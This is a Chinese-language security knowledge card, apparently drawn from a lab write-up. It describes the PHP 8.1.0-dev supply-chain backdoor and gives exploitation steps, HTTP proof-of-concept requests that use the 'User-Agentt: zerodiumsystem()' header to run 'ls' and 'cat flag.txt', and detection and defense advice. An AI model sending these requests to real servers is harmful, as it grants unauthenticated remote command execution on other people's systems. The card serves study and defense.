---
id: web-php-rce-php-810-dev-user-agentt-zerodiumsystem-backdoor
title: PHP 8.1.0-dev 后门：User-Agentt 头 zerodiumsystem() 包裹系统命令直接执行并回显
type: scenario
domain: web
path: web/php/rce
technique: php-810-dev-user-agentt-zerodiumsystem-backdoor
aliases:
- PHP 8.1.0-dev 后门
- zerodiumsystem
- User-Agentt
- php 8.1 backdoor
- X-Powered-By PHP/8.1.0-dev
- PHP 开发版源码投毒后门
tags:
- php
- backdoor
- rce
- user-agent
- http-header
- supply-chain
- unauth
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-16'
updated: '2026-11-16'
verification:
  verified_by: verifier-V850
  verified_at: '2026-11-16T08:09:35+08:00'
  notes: '已对照原文与全部61张本地图核对：图25 Wappalyzer PHP 8.1.0、图26 Burp 响应 X-Powered-By: PHP/8.1.0-dev、图27 User-Agentt: zerodiumsystem("ls"); 回显 flag.txt/index.php、图28 cat flag.txt 回显 flag 均与卡片一致；头名双t、无需认证、任意路径可打符合原文。原文未给受影响版本区间（PHP 8.1.0-dev 为被投毒构建指纹），未设 versions。dedup 仅 header 后门/phpStudy 等 related；dup-scan 无本卡 pair。未在本地环境复现后门。'
---

## 一句话结论

当目标由被投毒的 PHP 8.1.0-dev 构建承载时，任意 HTTP 请求只要带上非常规请求头 `User-Agentt: zerodiumsystem("命令");`，后门就会执行引号内的系统命令并把输出直接写回响应体；无需认证、无需上传文件、与请求路径无关，单请求即可拿命令执行回显。

## 原理

- **后门在语言运行时，不在业务代码**：被篡改的是 PHP 8.1.0-dev 的源码构建（2021 年 php-src 开发分支被注入恶意提交），后门逻辑位于 PHP 处理 HTTP 请求头的位置，因此由该 PHP 承载的任何页面、任何路径都可触发，不依赖目标应用自身是否存在漏洞。
- **触发头名刻意拼错**：后门检查的是 `User-Agentt`（结尾两个 t），而不是标准 `User-Agent`；正常浏览器不会发出这个头，等于给攻击者留了一条隐蔽通道。
- **magic 前缀 + 括号内命令**：当 `User-Agentt` 的值以 `zerodiumsystem(` 开头时，后门把括号内的字符串当作系统命令执行（等价于 `system()`），并把执行输出返回给客户端。原文实测 `zerodiumsystem("ls");` 的回显中出现 `flag.txt` 与 `index.php`，再执行 `zerodiumsystem("cat flag.txt");` 直接读到 flag。
- **为什么是单点**：命令执行发生在请求处理早期、业务路由之前，因此不需要登录态、Cookie、CSRF token 或任何参数；只要目标进程确实是该后门构建即可。
- **版本识别**：原文用 Wappalyzer 将 `192.168.1.10:8080` 识别为 PHP 8.1.0，也可以在响应头看到 `X-Powered-By: PHP/8.1.0-dev`；`-dev` 后缀是该后门构建的关键特征（正式发布的 PHP 版本不含此逻辑）。

## 触发条件

- 目标 Web 服务运行的是被投毒的 PHP 8.1.0-dev 构建：响应头 `X-Powered-By` 为 `PHP/8.1.0-dev`，或指纹工具识别为 PHP 8.1.0 且版本带 dev 标识。
- 攻击者能向任意由该 PHP 处理的 URL 发送 HTTP 请求（原文目标首页只有一个 `hello world`，同样可打）。
- 中间设备没有剥离/重写 `User-Agentt` 这个非标准头（大多数 WAF 默认不处理它）。

## 利用步骤

1. 指纹确认：浏览器插件或抓包查看 `X-Powered-By: PHP/8.1.0-dev`（原文 Wappalyzer 显示 PHP 8.1.0，Burp 响应头显示 `PHP/8.1.0-dev`）。
2. 发送带后门头的请求探测命令执行：`User-Agentt: zerodiumsystem("ls");`，观察响应体是否直接出现命令输出。
3. 按需替换命令读取文件、执行系统命令：`User-Agentt: zerodiumsystem("cat flag.txt");`，输出回显在响应体中。
4. 若命令含引号或特殊字符，按目标 shell 语义转义；后门不做认证，无需会话。

## PoC

```http
GET / HTTP/1.1
Host: target:8080
User-Agentt: zerodiumsystem("ls");

HTTP/1.1 200 OK
X-Powered-By: PHP/8.1.0-dev
...
flag.txt
index.php
```

```http
GET / HTTP/1.1
Host: target:8080
User-Agentt: zerodiumsystem("cat flag.txt");
```

响应体直接返回命令输出（原文为靶场 flag）。只要响应头仍是 `PHP/8.1.0-dev`，无需更换路径或方法。

## 变体与关联

- 同类「请求头触发」后门：phpStudy `php_xmlrpc.dll` 的 `Accept-Charset` Base64 后门见 [[web-php-rce-phpstudy-xmlrpc-accept-charset-backdoor]]；自定义 header 校验 + `call_user_func` 的隐蔽后门见 [[web-php-rce-header-gated-backdoor-call-user-func]]。
- 本卡属于源码/供应链投毒类：后门不在应用代码里，常规代码审计与业务漏洞扫描都发现不了，只能靠版本指纹与运行时行为识别。
- 变体：若目标禁止非常规头，可尝试把命令放进 `User-Agentt` 的括号内并用编码绕过中间设备；核心始终是 magic 头名与前缀。

## 检测与防御

- **资产清点**：生产环境禁止使用 PHP 开发版（任何 `-dev` 构建）；检查 `X-Powered-By`、`php -v` 与镜像来源，发现 `PHP/8.1.0-dev` 立即下线重建。
- **检测**：在 HTTP 日志/NDR 中检索 `User-Agentt` 请求头与 `zerodiumsystem(` 特征，命中即高置信后门利用；同时监控 PHP 进程异常执行 `system`/`sh`/`cmd` 子进程。
- **防御**：从官方发布渠道获取 PHP 正式版并校验哈希；WAF 可临时阻断 `User-Agentt`，但不能替代升级；对容器镜像与 CI 构建产物做完整性校验，防止开发分支投毒进入生产。
